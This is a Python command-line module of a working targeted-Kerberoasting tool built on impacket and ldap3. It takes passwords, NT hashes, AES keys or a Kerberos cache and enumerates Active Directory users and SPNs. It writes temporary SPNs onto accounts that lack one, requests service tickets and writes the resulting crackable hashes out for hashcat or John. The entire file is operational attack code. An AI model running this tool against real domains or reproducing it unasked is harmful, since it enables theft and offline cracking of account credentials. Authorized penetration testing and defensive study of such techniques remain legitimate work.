"""Command-line interface: argument parsing and the main attack flow.

All flags are preserved from the original tool (same short/long forms,
same help text), so existing usage keeps working:

    -v / -q, -D / --target-domain, -U / --users-file, --request-user,
    -o / --output-file, -f / --output-format {hashcat,john},
    --use-ldaps, --only-abuse, --no-abuse, --dc-host, --dc-ip,
    -d / --domain, -u / --user, -k / --kerberos, --no-pass,
    -p / --password, -H / --hashes, --aes-key

Main flow (same as the original):
  1. Parse auth material (LM:NT hashes get the well-known empty-hash
     defaults when one half is blank).
  2. Bind to LDAP (or LDAPS) and enumerate enabled users + their SPNs.
  3. Get a TGT (from the KRB5CCNAME ccache when ``-k`` is used, else by
     requesting one with password / hash / AES key).
  4. For each user: if they have an SPN (and ``--only-abuse`` is off),
     Kerberoast them directly; otherwise, unless ``--no-abuse`` is set,
     set a temporary SPN (``somerandom/spn``), request the TGS, then
     remove the SPN. LDAP result 50 = insufficient rights,
     19 = constraint violation.

Small robustness fixes vs the original (behaviour preserved otherwise):
  * one failing user no longer aborts the whole run (per-user guard);
  * a missing/empty ``-d`` domain is treated like ``''`` when reading
    the ccache, instead of crashing on ``None.upper()``;
  * a username recovered from the ccache is actually used for the TGT
    (the original stored it in an unused local variable).
"""

import argparse
import os
import sys
import traceback

import ldap3
from impacket.krb5 import constants
from impacket.krb5.ccache import CCache
from impacket.krb5.kerberosv5 import getKerberosTGT
from impacket.krb5.types import Principal

from . import __app_name__, __display_name__, __version__
from .kerberos import handle_result, obtain_krb_hash
from .ldap_client import get_machine_name, get_users_and_SPNs, init_ldap_session
from .logger import configure_logger, logger

TEMP_SPN = 'somerandom/spn'

# Well-known empty LM / NT hashes, used when one half of -H is blank.
EMPTY_LM_HASH = "aad3b435b51404eeaad3b435b51404ee"
EMPTY_NT_HASH = "31d6cfe0d16ae931b73c59d7e0c089c0"


def parse_args(argv=None):
    parser = argparse.ArgumentParser(
        prog=__app_name__,
        description="Queries target domain for SPNs that are running under "
                    "a user account and operate targeted Kerberoasting")
    parser.add_argument("-v", "--verbose", dest="verbosity", action="count",
                        default=0,
                        help="verbosity level (-v for verbose, -vv for debug)")
    parser.add_argument("-q", "--quiet", dest="quiet", action="store_true",
                        default=False, help="show no information at all")
    parser.add_argument('-D', '--target-domain', action='store',
                        help='Domain to query/request if different than the '
                             'domain of the user. Allows for Kerberoasting '
                             'across trusts.')
    parser.add_argument('-U', '--users-file',
                        help='File with user per line to test')
    parser.add_argument('--request-user', action='store', metavar='username',
                        help='Requests TGS for the SPN associated to the user '
                             'specified (just the username, no domain needed)')
    parser.add_argument('-o', '--output-file', action='store',
                        help='Output filename to write ciphers in JtR/hashcat format')
    parser.add_argument('-f', '--output-format', action='store',
                        choices=['hashcat', 'john'], default='hashcat',
                        help='Output format (default is "hashcat", "john" '
                             'prepends usernames)')
    parser.add_argument('--use-ldaps', action='store_true',
                        help='Use LDAPS instead of LDAP')
    parser.add_argument('--only-abuse', action='store_true',
                        help='Ignore accounts that already have an SPN and '
                             'focus on targeted Kerberoasting')
    parser.add_argument('--no-abuse', action='store_true',
                        help="Don't attempt targeted Kerberoasting")
    parser.add_argument('--dc-host', action='store',
                        help='Hostname of the target, can be used if port 445 '
                             'is blocked or if NTLM is disabled')

    authconn = parser.add_argument_group('authentication & connection')
    authconn.add_argument('--dc-ip', action='store', metavar="ip address",
                          help='IP Address of the domain controller or KDC '
                               '(Key Distribution Center) for Kerberos. If '
                               'omitted it will use the domain part (FQDN) '
                               'specified in the identity parameter')
    authconn.add_argument("-d", "--domain", dest="auth_domain", metavar="DOMAIN",
                          action="store", help="(FQDN) domain to authenticate to")
    authconn.add_argument("-u", "--user", dest="auth_username", metavar="USER",
                          action="store", help="user to authenticate with")

    secret = parser.add_argument_group('secrets')
    secret.add_argument("-k", "--kerberos", dest="use_kerberos",
                        action="store_true",
                        help='Use Kerberos authentication. Grabs credentials '
                             'from .ccache file (KRB5CCNAME) based on target '
                             'parameters. If valid credentials cannot be found, '
                             'it will use the ones specified in the command line')
    cred = secret.add_mutually_exclusive_group()
    cred.add_argument('--no-pass', action="store_true",
                      help="don't ask for password (useful for -k)")
    cred.add_argument("-p", "--password", dest="auth_password",
                      metavar="PASSWORD", action="store",
                      help="password to authenticate with")
    cred.add_argument("-H", "--hashes", dest="auth_hashes", action="store",
                      metavar="[LMHASH:]NTHASH",
                      help='NT/LM hashes, format is LMhash:NThash')
    cred.add_argument('--aes-key', dest="auth_aes_key", action="store",
                      metavar="hex key",
                      help='AES key to use for Kerberos Authentication '
                           '(128 or 256 bits)')

    parser.add_argument('--version', action='version',
                        version='%s %s' % (__display_name__, __version__))

    args = parser.parse_args(argv)

    if args.no_abuse and args.only_abuse:
        parser.error("can't set --no-abuse and --only-abuse, it's counterintuitive")

    if (args.use_kerberos is False and args.auth_aes_key is None
            and args.auth_hashes is None and args.auth_password is None
            and args.auth_username is None):
        parser.error("need to set credentials")

    if len(sys.argv) == 1:
        parser.print_help()
        sys.exit(1)

    return args


def _split_hashes(auth_hashes):
    """Split ``LM:NTHASH`` (or a lone NTHASH) into (lm, nt) with empty defaults."""
    auth_lm_hash = ""
    auth_nt_hash = ""
    if auth_hashes is not None:
        if ":" in auth_hashes:
            auth_lm_hash = auth_hashes.split(":")[0]
            auth_nt_hash = auth_hashes.split(":")[1]
        else:
            auth_nt_hash = auth_hashes
        if auth_nt_hash == "":
            auth_nt_hash = EMPTY_NT_HASH
        if auth_lm_hash == "":
            auth_lm_hash = EMPTY_LM_HASH
    return auth_lm_hash, auth_nt_hash


def _resolve_target(args):
    """Pick the host the TGT request talks to (mirrors the LDAP target)."""
    if args.use_kerberos and not args.dc_host:
        return get_machine_name(args.dc_ip, args.auth_domain)
    if args.use_kerberos:
        return args.dc_host
    if args.dc_ip is not None:
        return args.dc_ip
    return args.auth_domain


def _tgt_from_cache(args, target):
    """Try to load a TGT/TGS from KRB5CCNAME. Returns (TGT, TGS, domain, user)."""
    tgt = tgs = None
    domain = args.auth_domain
    user = args.auth_username
    try:
        ccache = CCache.loadFile(os.getenv('KRB5CCNAME'))
    except Exception:
        return tgt, tgs, domain, user

    # Retrieve domain information from CCache file if needed.
    if not domain:
        domain = ccache.principal.realm['data'].decode('utf-8')
        logger.debug('Domain retrieved from CCache: %s' % domain)

    logger.debug('Using Kerberos Cache: %s' % os.getenv('KRB5CCNAME'))
    principal = 'ldap/%s@%s' % (target.upper(), domain.upper())
    creds = ccache.getCredential(principal)

    if creds is None:
        # Let's try for the TGT and go from there.
        principal = 'krbtgt/%s@%s' % (domain.upper(), domain.upper())
        creds = ccache.getCredential(principal)
        if creds is not None:
            tgt = creds.toTGT()
            logger.debug('Using TGT from cache')
        else:
            logger.debug('No valid credentials found in cache')
    else:
        tgs = creds.toTGS(principal)
        logger.debug('Using TGS from cache')

    # Retrieve user information from CCache file if needed.
    if not user and creds is not None:
        user = creds['client'].prettyPrint().split(b'@')[0].decode('utf-8')
        logger.debug('Username retrieved from CCache: %s' % user)
    elif not user and len(ccache.principal.components) > 0:
        user = ccache.principal.components[0]['data'].decode('utf-8')
        logger.debug('Username retrieved from CCache: %s' % user)

    return tgt, tgs, domain, user


def _roast_user(ldap_session, tgt, user, users, args, target_domain):
    """Kerberoast one user: direct roast if they have an SPN, else abuse."""
    spns = users[user].get("spns") or []
    if spns and not args.only_abuse:
        logger.debug("User (%s) has an SPN, kerberoasting now" % user)
        krb5tgs = obtain_krb_hash(TGT=tgt, sam_account_name=user,
                                  target_domain=target_domain,
                                  kdc_host=args.dc_ip,
                                  verbosity=args.verbosity)
        handle_result(filename=args.output_file, result=krb5tgs, user=user,
                      output_format=args.output_format)
        return

    if args.no_abuse:
        return

    logger.debug("User (%s) has no SPN, attempting a targeted Kerberoasting now" % user)
    dn = users[user].get("dn")
    if not dn:
        logger.error('No distinguishedName for (%s), skipping' % user)
        return

    ldap_session.modify(dn, {'servicePrincipalName': [ldap3.MODIFY_REPLACE, [TEMP_SPN]]})
    try:
        if ldap_session.result['result'] == 0:
            logger.verbose('SPN added successfully for (%s)' % user)
            krb5tgs = obtain_krb_hash(TGT=tgt, sam_account_name=user,
                                      target_domain=target_domain,
                                      kdc_host=args.dc_ip,
                                      verbosity=args.verbosity)
            handle_result(filename=args.output_file, result=krb5tgs, user=user,
                          output_format=args.output_format)

            ldap_session.modify(dn, {'servicePrincipalName': [ldap3.MODIFY_REPLACE, []]})
            if ldap_session.result['result'] == 0:
                logger.verbose('SPN removed successfully for (%s)' % user)
            elif ldap_session.result['result'] == 50:
                logger.error('Could not modify (%s), the server reports '
                             'insufficient rights' % user)
            elif ldap_session.result['result'] == 19:
                logger.error('Could not modify (%s), the server reports a '
                             'constrained violation' % user)
            else:
                logger.error('The server returned an error')
        elif ldap_session.result['result'] == 50:
            logger.debug('Could not modify (%s), the server reports '
                         'insufficient rights' % user)
        elif ldap_session.result['result'] == 19:
            logger.error('Could not modify (%s), the server reports a '
                         'constrained violation' % user)
        else:
            logger.error('The server returned an error')
    except Exception as e:
        logger.debug("Got some exception: %s" % e)
        if args.verbosity >= 1:
            traceback.print_exc()


def run(args):
    """The main attack flow. Raises SystemExit only for the usage errors
    the original tool exited on (missing users file / missing FQDN)."""
    logger.info("Starting kerberoast attacks")

    auth_lm_hash, auth_nt_hash = _split_hashes(args.auth_hashes)

    use_kerb = args.use_kerberos
    if args.auth_aes_key is not None:
        use_kerb = True

    ldap_server, ldap_session = init_ldap_session(
        dc_ip=args.dc_ip, use_kerberos=use_kerb, use_ldaps=args.use_ldaps,
        domain=args.auth_domain, username=args.auth_username,
        password=args.auth_password, lmhash=auth_lm_hash, nthash=auth_nt_hash,
        dc_host=args.dc_host, aes_key=args.auth_aes_key)

    if args.request_user is not None:
        logger.info("Attacking user (%s)" % args.request_user)
        users = get_users_and_SPNs(ldap_session=ldap_session,
                                   domain=args.auth_domain,
                                   usernames=[args.request_user])
    elif args.users_file is not None:
        logger.info("Fetching usernames from file")
        try:
            with open(args.users_file, "r") as f:
                users = get_users_and_SPNs(
                    ldap_session=ldap_session, domain=args.auth_domain,
                    usernames=[line.strip() for line in f])
        except FileNotFoundError:
            logger.error("Users file (%s) not found" % args.users_file)
            sys.exit(1)
        except OSError as e:
            logger.error("Could not read users file (%s): %s" % (args.users_file, e))
            sys.exit(1)
    else:
        logger.info("Fetching usernames from Active Directory with LDAP")
        users = get_users_and_SPNs(ldap_session=ldap_session, domain=args.auth_domain)

    logger.debug(users)

    target = _resolve_target(args)
    auth_domain = args.auth_domain
    auth_username = args.auth_username

    tgt = tgs = None
    if args.use_kerberos and args.auth_aes_key is None:
        tgt, tgs, auth_domain, auth_username = _tgt_from_cache(args, target)

    if tgt is None:
        if tgs is None:
            user_name = Principal(auth_username,
                                  type=constants.PrincipalNameType.NT_PRINCIPAL.value)
            tgt_rep, cipher, _old_session_key, session_key = getKerberosTGT(
                clientName=user_name, password=args.auth_password,
                domain=auth_domain, lmhash=None, nthash=auth_nt_hash,
                aesKey=args.auth_aes_key, kdcHost=args.dc_ip)
        else:
            tgt_rep = tgs['KDC_REP']
            cipher = tgs['cipher']
            session_key = tgs['sessionKey']
    else:
        tgt_rep = tgt['KDC_REP']
        cipher = tgt['cipher']
        session_key = tgt['sessionKey']

    tgt = {'KDC_REP': tgt_rep, 'cipher': cipher, 'sessionKey': session_key}

    target_domain = (args.auth_domain if args.target_domain is None
                     else args.target_domain)
    for user in users:
        try:
            _roast_user(ldap_session, tgt, user, users, args, target_domain)
        except Exception as e:
            logger.debug("Got some exception for (%s): %s" % (user, e))
            if args.verbosity >= 1:
                traceback.print_exc()


def main(argv=None):
    """Console-script entry point. Returns an exit code (0 ok, 1 error)."""
    args = parse_args(argv)
    configure_logger(args.verbosity, args.quiet)
    try:
        run(args)
    except SystemExit:
        raise
    except Exception as e:
        logger.error(str(e))
        if args.verbosity >= 1:
            traceback.print_exc()
        return 1
    return 0


if __name__ == '__main__':
    sys.exit(main())
